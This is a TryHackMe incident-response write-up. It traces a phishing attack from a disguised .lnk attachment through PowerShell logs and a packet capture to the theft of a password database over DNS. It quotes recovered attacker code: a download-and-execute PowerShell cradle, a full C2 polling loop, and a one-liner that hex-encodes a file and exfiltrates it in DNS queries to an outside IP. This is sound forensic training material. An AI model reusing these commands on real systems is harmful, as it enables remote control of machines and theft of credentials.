# Boogeyman 1 | TryHackMe Writeup

- **Author:** [n1cebot](https://github.com/n1cebot)
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **OS:** Windows
- **Room:** [Boogeyman 1](https://tryhackme.com/room/boogeyman1)
- **Category:** Incident Response
- **Tools:** jq, Wireshark, tshark, lnkparse

## Scenario

> Uncover the secrets of the new emerging threat, the Boogeyman.
>
> In this room, you will be tasked to analyse the Tactics, Techniques, and Procedures (TTPs) executed by a threat group, from obtaining initial access until achieving its objective.
>
> Julianne, a finance employee working for Quick Logistics LLC, received a follow-up email regarding an unpaid invoice from their business partner, B Packaging Inc. Unbeknownst to her, the attached document was malicious and compromised her workstation.
>
> The security team was able to flag the suspicious execution of the attachment, in addition to the phishing reports received from the other finance department employees, making it seem to be a targeted attack on the finance team. Upon checking the latest trends, the initial TTP used for the malicious attachment is attributed to the new threat group named Boogeyman, known for targeting the logistics sector.
>
> You are tasked to analyse and assess the impact of the compromise.

This room follows one attack from the phishing email all the way to data exfiltration. I wanted to practise connecting evidence from three different sources: an email, PowerShell logs and a packet capture.

## Questions

- **Q1.** What is the email address used to send the phishing email?
- **Q2.** What is the email address of the victim?
- **Q3.** What is the name of the third-party mail relay service used by the attacker based on the DKIM-Signature and List-Unsubscribe headers?
- **Q4.** What is the name of the file inside the encrypted attachment?
- **Q5.** What is the password of the encrypted attachment?
- **Q6.** Based on the result of the lnkparse tool, what is the encoded payload found in the Command Line Arguments field?
- **Q7.** What are the domains used by the attacker for file hosting and C2?
- **Q8.** What is the name of the enumeration tool downloaded by the attacker?
- **Q9.** What is the file accessed by the attacker using the downloaded sq3.exe binary?
- **Q10.** What is the software that uses the file in Q3? *[the file from Q9]*
- **Q11.** What is the name of the exfiltrated file?
- **Q12.** What type of file uses the .kdbx file extension?
- **Q13.** What is the encoding used during the exfiltration attempt of the sensitive file?
- **Q14.** What is the tool used for exfiltration?
- **Q15.** What software is used by the attacker to host its presumed file/payload server?
- **Q16.** What HTTP method is used by the C2 for the output of the commands executed by the attacker?
- **Q17.** What is the protocol used during the exfiltration activity?
- **Q18.** What is the password of the exfiltrated file?
- **Q19.** What is the credit card number stored inside the exfiltrated file?

## Artefacts

The room gives three artefacts:

- `dump.eml` - a copy of the phishing email,
- `powershell.json` - PowerShell logs from Julianne's workstation, converted from the original `powershell.evtx` with the `evtx2json` tool,
- `capture.pcapng` - a packet capture from the same workstation.

```bash
ubuntu@tryhackme:~/Desktop/artefacts$ ls -la
total 51112
drwxrwxr-x 3 ubuntu ubuntu     4096 Jan 14  2023 .
drwxr-xr-x 3 ubuntu ubuntu     4096 Jan 13  2023 ..
-rw-rw-r-- 1 ubuntu ubuntu 50589740 Jan 14  2023 capture.pcapng
-rw-r--r-- 1 ubuntu ubuntu    13614 Jan 13  2023 dump.eml
drwxrwxr-x 5 ubuntu ubuntu     4096 Jan 14  2023 evtx2json
-rw-r--r-- 1 ubuntu ubuntu  1118208 Jan 13  2023 powershell.evtx
-rw-rw-r-- 1 ubuntu ubuntu   594270 Jan 14  2023 powershell.json
```

## Email Analysis

I started by opening `dump.eml` in Thunderbird. It looks like a normal payment reminder from "Arthur Griffin" at B Packaging Inc. It asks Julianne to check the attached document and gives her a code to open the encrypted file.

![Body of the phishing email](images/phishing-email-body.png)

### Sender and recipient

The header already shows who sent the email and to whom. The sender is `[REDACTED]` (Q1) and the recipient is `[REDACTED]` (Q2).

![Thunderbird header with sender and recipient](images/thunderbird-email-headers.png)

### Mail relay

The question pointed me to the DKIM-Signature and List-Unsubscribe headers, so I opened the message source with Ctrl+U. There are two DKIM-Signature headers. The first one is signed by the sender's own domain (`d=bpakcaging.xyz`), but the second one is signed by a different domain. The List-Unsubscribe header also has a bounces address on that same service. So the email didn't come straight from the attacker's server, it went out through a third-party relay, `[REDACTED]` (Q3).

![Message source with DKIM-Signature and List-Unsubscribe headers](images/email-source-dkim-headers.png)

The source also has the send date: `Fri, 13 Jan 2023 09:25:26 +0000`.

### The attachment

The password for the attachment is right in the email body: `[REDACTED]` (Q5).

In `dump.eml` the attachment is stored as a Base64 block. I copied it from the message source, decoded it into a zip file and unzipped it with the password from the email.

```bash
ubuntu@tryhackme:~/Desktop/artefacts$ echo "UEsDBBQAAQAIAGiGLVZRFQDJ3gIAACgJAAAUAAAA[snip]" | base64 -d > Invoice.zip
ubuntu@tryhackme:~/Desktop/artefacts$ ls
Invoice.zip  capture.pcapng  dump.eml  evtx2json  powershell.evtx  powershell.json
ubuntu@tryhackme:~/Desktop/artefacts$ unzip Invoice.zip
Archive:  Invoice.zip
[Invoice.zip] [REDACTED] password:
  inflating: [REDACTED]
```

Inside there's one file, `[REDACTED]` (Q4). It isn't an invoice document at all. It's a Windows shortcut (`.lnk`).

### What the shortcut runs

To see what happens when someone opens the shortcut, I used `lnkparse`. It parses `.lnk` files and shows things like the target path and command line arguments.

```bash
ubuntu@tryhackme:~/Desktop/artefacts$ lnkparse [REDACTED]
[snip]
   DATA
      Description: Invoice Jan 2023
      Relative path: ..\..\..\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
      Working directory: C:
      Command line arguments: -nop -windowstyle hidden -enc [REDACTED]
      Icon location: C:\Users\Administrator\Desktop\excel.ico
```

The shortcut starts `powershell.exe` with:

- `-nop` - NoProfile, doesn't load the user's PowerShell profile,
- `-windowstyle hidden` - no visible window,
- `-enc` - EncodedCommand, the command is passed as Base64.

The icon is `excel.ico`, so in Explorer the file looks like an Excel spreadsheet. The Base64 string after `-enc` is the encoded payload `[REDACTED]` (Q6).

## Endpoint Analysis (PowerShell Logs)

### Decoding the first stage

I decoded the payload in CyberChef with this recipe:

```
From Base64 (Remove non-alphabet chars)
Remove null bytes
```

The null bytes are there because `-EncodedCommand` expects Base64 of a UTF-16LE string. After decoding, every second byte is `0x00`, and without removing them the output is hard to read.

![CyberChef decoding the -enc payload](images/cyberchef-decode-lnk-payload.png)

```
iex (new-object net.webclient).downloadstring('http://[REDACTED]/update')
```

So the shortcut downloads a script from `/update` and runs it straight in memory with `iex`. That gave me the first attacker domain, and since it was serving a payload, it looked like the file hosting server.

### Web requests and the C2 loop

Next, I wanted to see every web request in the logs. I searched `ScriptBlockText` for `Invoke-WebRequest` and its alias `iwr`:

```bash
ubuntu@tryhackme:~/Desktop/artefacts$ cat powershell.json | jq '.ScriptBlockText' | grep -E '(Invoke-WebRequest|iwr)'
"$s='[REDACTED]:8080';$i='8cce49b0-b86459bb-27fe2489';$p='http://';$v=Invoke-WebRequest -UseBasicParsing -Uri $p$s/8cce49b0 -Headers @{\"X-38d2-8f49\"=$i};while ($true){$c=(Invoke-WebRequest -UseBasicParsing -Uri $p$s/b86459bb -Headers @{\"X-38d2-8f49\"=$i}).Content;if ($c -ne 'None') {$r=iex $c -ErrorAction Stop -ErrorVariable e;$r=Out-String -InputObject $r;$t=Invoke-WebRequest -Uri $p$s/27fe2489 -Method [REDACTED] -Headers @{\"X-38d2-8f49\"=$i} -Body ([System.Text.Encoding]::UTF8.GetBytes($e+$r) -join ' ')} sleep 0.8}\n"
"iwr http://[REDACTED]/sb.exe -outfile sb.exe;pwd"
"iwr http://[REDACTED]/sq3.exe -outfile sq3.exe;pwd"
```

The first line is the C2 loop. This is how it works:

- it sends a first request to `/8cce49b0` with the session ID in the `X-38d2-8f49` header (looks like a check-in),
- then every 0.8 s it asks `/b86459bb` for a command,
- if the answer isn't `None`, it runs the command with `iex`,
- it sends the output (and any errors) to `/27fe2489`. The body is the output as UTF-8 bytes joined with spaces, so the C2 gets plain decimal numbers instead of text.

The other two lines download `sb.exe` and `sq3.exe` from the file hosting domain. Most of the attacker's commands end with `;pwd`, which prints the current directory after the command runs.

The two domains used by the attacker are `[REDACTED]` (Q7): one for file hosting and one for C2 on port 8080.

### Enumeration tool

The iwr results showed two binaries, but their names alone didn't tell me which one was the enumeration tool. The first stage used `iex` together with `DownloadString`, so I also searched for `Invoke-Expression` / `iex` to find other scripts loaded that way:

```bash
ubuntu@tryhackme:~/Desktop/artefacts$ cat powershell.json | jq '.ScriptBlockText' | grep -E '(Invoke-Expression|iex)'
"iex(new-object net.webclient).downloadstring('https://github.com/S3cur3Th1sSh1t/PowerSharpPack/blob/master/PowerSharpBinaries/Invoke-[REDACTED].ps1');pwd"
"$s='[REDACTED]:8080';$i='8cce49b0-b86459bb-27fe2489';$p='http://';$v=Invoke-WebRequest -UseBasicParsing -Uri $p$s/8cce49b0 -Headers @{\"X-38d2-8f49\"=$i};while ($true){$c=(Invoke-WebRequest -UseBasicParsing -Uri $p$s/b86459bb -Headers @{\"X-38d2-8f49\"=$i}).Content;if ($c -ne 'None') {$r=iex $c -ErrorAction Stop -ErrorVariable e;$r=Out-String -InputObject $r;$t=Invoke-WebRequest -Uri $p$s/27fe2489 -Method [REDACTED] -Headers @{\"X-38d2-8f49\"=$i} -Body ([System.Text.Encoding]::UTF8.GetBytes($e+$r) -join ' ')} sleep 0.8}\n"
"iex (new-object net.webclient).downloadstring('http://[REDACTED]/update')"
```

The first line loads a script from the PowerSharpPack repo on GitHub. That's a host enumeration tool, `[REDACTED]` (Q8).

### Reading the notes database with sq3.exe

Then I checked what the attacker did with `sq3.exe`:

```bash
ubuntu@tryhackme:~/Desktop/artefacts$ cat powershell.json | jq '.ScriptBlockText' | grep 'sq3.exe'
".\\Music\\sq3.exe AppData\\Local\\Packages\\[REDACTED]\\LocalState\\[REDACTED] \"SELECT * from NOTE limit 100\";pwd"
"sq3.exe AppData\\Local\\Packages\\[REDACTED]\\LocalState\\;pwd"
"iwr http://[REDACTED]/sq3.exe -outfile sq3.exe;pwd"
```

The attacker ran an SQL query (`SELECT * from NOTE limit 100`) against an SQLite database file. The path in the command is relative, so it starts from PowerShell's current directory. To build the full path I needed the username, so I searched the logs for `Users\`:

```bash
ubuntu@tryhackme:~/Desktop/artefacts$ cat powershell.json | jq '.ScriptBlockText' | grep 'Users\\'
"ls C:\\Users\\j.westcott\\Documents\\[REDACTED];pwd"
"$file='C:\\Users\\j.westcott\\Documents\\[REDACTED]'; $destination = \"167.71.211.113\"; $bytes = [System.IO.File]::ReadAllBytes($file);;pwd"
```

The user is `j.westcott`. I assumed the commands ran from her profile folder, so the full path of the file would be `[REDACTED]` (Q9).

I didn't know this database file, so I looked it up. It's the local database of `[REDACTED]` (Q10), where the app keeps all notes, their formatting and settings.

### Exfiltration of the sensitive file

The second line of the `Users\` search was more interesting. It reads a file from Julianne's Documents folder into `$bytes` and sets `$destination` to `167.71.211.113`. The `.kdbx` extension was new to me too. A quick search showed it's the database format of `[REDACTED]` (Q12), a password manager.

To see what happened with `$bytes` next, I needed the commands in order. grep alone gives lines without context, so I sorted the logs by `Timestamp` and printed only `ScriptBlockText`:

```bash
ubuntu@tryhackme:~/Desktop/artefacts$ cat powershell.json | jq -s -c 'sort_by(.Timestamp) | .[] | {ScriptBlockText}'
[snip]
{"ScriptBlockText":"{ Set-StrictMode -Version 1; $_.OriginInfo }"}
{"ScriptBlockText":"$file='C:\\Users\\j.westcott\\Documents\\[REDACTED]'; $destination = \"167.71.211.113\"; $bytes = [System.IO.File]::ReadAllBytes($file);;pwd"}
{"ScriptBlockText":null}
{"ScriptBlockText":"{ Set-StrictMode -Version 1; $_.PSMessageDetails }"}
{"ScriptBlockText":"{ Set-StrictMode -Version 1; $this.Exception.InnerException.PSMessageDetails }"}
{"ScriptBlockText":"{ Set-StrictMode -Version 1; $_.ErrorCategory_Message }"}
{"ScriptBlockText":"{ Set-StrictMode -Version 1; $_.OriginInfo }"}
{"ScriptBlockText":"$[REDACTED] = ($bytes|ForEach-Object ToString X2) -join '';;pwd"}
{"ScriptBlockText":null}
{"ScriptBlockText":"{ Set-StrictMode -Version 1; $_.PSMessageDetails }"}
{"ScriptBlockText":"{ Set-StrictMode -Version 1; $this.Exception.InnerException.PSMessageDetails }"}
{"ScriptBlockText":"{ Set-StrictMode -Version 1; $_.ErrorCategory_Message }"}
{"ScriptBlockText":"{ Set-StrictMode -Version 1; $_.OriginInfo }"}
{"ScriptBlockText":"$split = $[REDACTED] -split '(\\S{50})'; ForEach ($line in $split) { [REDACTED] -q=A \"$line.bpakcaging.xyz\" $destination;} echo \"Done\";;pwd"}
{"ScriptBlockText":"{ Set-StrictMode -Version 1; $_.PSMessageDetails }"}
[snip]
```

What the jq options do:

- `-s` (slurp) reads all JSON objects into one array, so they can be sorted,
- `sort_by(.Timestamp)` sorts them by time,
- `.[]` splits the array back into single objects,
- `{ScriptBlockText}` keeps only that field,
- `-c` prints every object on one line.

The `Set-StrictMode` lines show up after almost every command, so I ignored them. Three commands right after each other show the whole exfiltration:

1. `ReadAllBytes` reads the file into `$bytes`.
2. `ForEach-Object ToString X2` formats every byte as two uppercase characters and `-join ''` glues them into one string. So the file was encoded as `[REDACTED]` (Q13).
3. `-split '(\S{50})'` cuts that string into 50-character pieces. Each piece is sent as a subdomain of `bpakcaging.xyz` with `[REDACTED]` (Q14) `-q=A` (an A record lookup). The second argument, `$destination`, means the lookups go directly to `167.71.211.113` and not to the normal resolver, so the attacker's server receives the file piece by piece.

So the file from the Documents folder, `[REDACTED]` (Q11), was the one that got exfiltrated.

## Network Traffic Analysis

### File server

I knew the file hosting domain from the decoded payload, so I filtered the HTTP requests to it in Wireshark:

```
http.host=="[REDACTED]"
```

![HTTP requests to the file hosting domain](images/wireshark-file-server-requests.png)

There are three GET requests to `167.71.211.113`: `/update`, `/sb.exe` and `/sq3.exe`. That's the same IP as `$destination` in the exfiltration commands. I followed the HTTP stream of the first request to see the server's response headers:

![HTTP stream of the /update request](images/http-stream-file-server-headers.png)

The `Server` header says `SimpleHTTP/0.6 [REDACTED]/3.10.7`, so the attacker hosted the files with a simple built-in HTTP server from `[REDACTED]` (Q15). The `Last-Modified` header also shows that `/update` was last changed at 16:58:33 GMT, about 12 minutes before the victim downloaded it.

### C2 traffic

Next, I filtered the requests to the C2 domain:

```
http.host contains "[REDACTED]"
```

![HTTP requests to the C2 server](images/wireshark-c2-http-requests.png)

The C2 server is `159.89.205.40` on port 8080. Most requests are GETs to `/b86459bb` about every 1.4 seconds, which is the loop asking for new commands. Between them there are requests to `/27fe2489` with an `application/x-www-form-urlencoded` body. That matches the C2 script from the logs: command output goes back to the C2 with `[REDACTED]` (Q16).

### Exfiltration traffic

From the logs I knew that the exfiltration went to `167.71.211.113`, so I filtered all traffic to that IP:

```
ip.dst==167.71.211.113
```

![Exfiltration traffic to the attacker's server](images/wireshark-exfiltration-queries.png)

There are lots of "Standard query A" requests for names like `03D9A29A67FB4BB50100030002100031C1F2E6BF714350BE58.bpakcaging...`, so these are the 50-character file chunks. Each chunk shows up three times in a row (frame lengths 163, 152 and 125), with PTR queries for `113.211.71.167.in-addr.arpa` in between. The protocol used for the exfiltration was `[REDACTED]` (Q17).

### Password of the exfiltrated file

The stolen file is a password database, so I needed its master password before I could look inside. The attacker read the notes database with `sq3.exe`, and I thought the notes could be a place where someone keeps a password. If so, the output of that command should be somewhere in the C2 traffic.

First, I looked for the C2 response that delivered the `sq3.exe` command:

```
http contains "sq3.exe"
```

![C2 response with the sq3.exe command](images/wireshark-c2-sq3-command.png)

The last packet (frame 44459) is the C2 answer to `GET /b86459bb`, and its body is the `sq3.exe` command. It's in TCP stream 749. The C2 loop sends the output in a new request right after the command runs, so I checked the next stream:

```
tcp.stream eq 750
```

![TCP stream 750 with the command output sent to the C2](images/wireshark-c2-post-stream.png)

Stream 750 is a request to `/27fe2489`, and its form item is a long list of decimal numbers. That's the `UTF8.GetBytes(...) -join ' '` part of the C2 script. So I put the body in CyberChef with `From Decimal` and the delimiter set to Space:

![CyberChef decoding the C2 POST body from decimal](images/cyberchef-decoded-c2-post-body.png)

The output is the content of two notes. One says `Master Password`, and the next one is the password itself: `[REDACTED]` (Q18). So Julianne kept the master password to her password vault in a note on the same machine.

At the end there's the `pwd` output, `C:\Users\j.westcott`, which also confirmed the full path I assumed for Q9.

### Rebuilding the stolen database

From the logs I knew how the file left the machine: converted to text, cut into 50-character chunks and sent as subdomains of `bpakcaging.xyz`. To get the credit card number, I had to put those chunks back together from the capture and open the database with the password from the previous step.

I used `tshark` for that:

```bash
ubuntu@tryhackme:~/Desktop/artefacts$ tshark -r capture.pcapng -Y '[REDACTED]' -T fields -e [REDACTED].qry.name | grep ".bpakcaging.xyz" | cut -f1 -d '.' | grep -v -e "[REDACTED]" -e "[REDACTED]" | uniq | tr -d '\n\r ' > extracted.[REDACTED]
ubuntu@tryhackme:~/Desktop/artefacts$
ubuntu@tryhackme:~/Desktop/artefacts$
ubuntu@tryhackme:~/Desktop/artefacts$ cat extracted.[REDACTED]
03D9A29A67FB4BB50100030002100031C1F2E6BF714350BE5805216AFC5AFF03040001000000042000AF4DE7A467FADFBFEBEB78AE194B03926333E0CC968727A1FF8CC4CD5151FAAC0520[snip]
85FD09FFAB3DF255B350D4110B9F0FE576F864F2A8A4ubuntu@tryhackme:~/Desktop/artefacts$
```

What each part does:

- `-r` reads the capture, `-Y` applies a display filter for the exfiltration protocol, and `-T fields -e ...qry.name` prints only the queried name,
- `grep ".bpakcaging.xyz"` keeps only queries to the attacker's domain,
- `cut -f1 -d '.'` keeps only the first label (the chunk). This way the last, shorter chunk doesn't get lost,
- `grep -v` drops the file hosting and C2 subdomains,
- `uniq` removes the repeated queries (each chunk was sent three times in a row),
- `tr -d '\n\r '` removes newlines and spaces, so I get one long string.

Then I turned the string back into binary with `xxd` (`-r` reverse, `-p` plain dump without offsets) and checked the result:

```bash
ubuntu@tryhackme:~/Desktop/artefacts$ xxd -r -p extracted.[REDACTED] database.kdbx
ubuntu@tryhackme:~/Desktop/artefacts$ file database.kdbx
database.kdbx: [REDACTED] password database 2.x KDBX
```

`file` only checks the header, so the real test was opening it. I opened `database.kdbx` with the password from the C2 output:

![Opening the database with the master password](images/database-master-key-prompt.png)

It worked. In the Homebanking group there's one entry, "Company Card". The card number is in the "Account Number" field (together with CVV and expiration date): `[REDACTED]` (Q19).

![Company Card entry in the stolen database](images/database-company-card-entry.png)

## Timeline

All times are UTC, 13 January 2023. The email time is from its `Date` header. Wireshark was showing relative time, so I used the `Date` header of the C2 response in frame 44459 (17:25:38 at 1373.97 s) as an anchor and calculated the rest from the relative times. The `/update` response `Date` (17:10:09) matched my calculation, so the anchor looks right.

| Time (UTC) | Event |
|---|---|
| 09:25 | Phishing email sent to Julianne through a third-party relay |
| 16:58 | `/update` last modified on the attacker's file server |
| ~17:10 | Shortcut opened, PowerShell downloads `/update`, C2 check-in and beaconing start |
| ~17:14 | `sb.exe` downloaded from the file server |
| ~17:23 | `sq3.exe` downloaded |
| ~17:25 | `sq3.exe` reads the notes database, output with the master password sent to the C2 |
| ~17:32 | Exfiltration of the password database starts (first chunk of the file) |

## Lessons Learned

- Sorting the PowerShell logs by `Timestamp` with `jq` made them readable like a story. With grep alone I got single lines without any order.
- Attacker scripts are worth reading line by line. The C2 loop already told me which HTTP method carried the output and why the bodies were just numbers.
- I learned how a file can be smuggled out inside name lookups and how to rebuild it with `tshark`, `uniq` and `xxd`. I had to check how many times each chunk was sent, otherwise the rebuilt file would be broken.
- A password manager doesn't help much if the master password sits in a note on the same machine. One `SELECT` on the notes database was enough for the attacker.
- Switching Wireshark to real timestamps would have made building the timeline a lot easier.
